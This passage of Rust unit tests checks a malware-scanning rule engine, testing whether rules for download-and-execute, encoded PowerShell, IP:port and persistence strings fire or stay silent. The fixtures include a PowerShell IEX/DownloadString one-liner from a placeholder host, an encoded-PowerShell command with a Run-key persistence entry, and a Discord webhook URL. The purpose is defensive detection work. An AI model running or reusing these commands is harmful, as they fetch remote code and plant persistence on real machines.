            strs: &benign,
            bytes: &[],
            path: "helper.ps1",
            signed: false,
        });
        assert!(
            !f1.iter().any(|f| f.rule == "script_download_exec"),
            "bare substring 'iex' without download method must NOT trigger script_download_exec"
        );

        let mal = vec!["IEX (New-Object Net.WebClient).DownloadString('http://x.y/p.ps1')".to_string()];
        let (f2, _) = match_rules(&MatchInput {
            kind: Kind::Script,
            pe: None,
            strs: &mal,
            bytes: &[],
            path: "drop.ps1",
            signed: false,
        });
        assert!(f2.iter().any(|f| f.rule == "script_download_exec"));
    }

    #[test]
    fn single_line_multi_ioc_all_fire() {
        let strs = vec![
            "powershell -enc AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA && reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v X /d http://1.2.3.4:4444/a".to_string()
        ];
        let (findings, _) = match_rules(&MatchInput {
            kind: Kind::Script,
            pe: None,
            strs: &strs,
            bytes: &[],
            path: "multi.bat",
            signed: false,
        });
        assert!(findings.iter().any(|f| f.rule == "ps_encoded"));
        assert!(findings.iter().any(|f| f.rule == "ip_port"));
        assert!(findings.iter().any(|f| f.rule == "persistence_string"));
    }

    #[test]
    fn text_files_zero_action_categories() {
        let strs = vec!["https://discord.com/api/webhooks/1234567890123456/abcdef1234567890abcdef".to_string()];
        let (findings, _) = match_rules(&MatchInput {
            kind: Kind::Text,
            pe: None,
            strs: &strs,
            bytes: &[],
            path: "notes.txt",
            signed: false,
        });
        assert!(findings.iter().all(|f| f.severity == 0));
    }
}
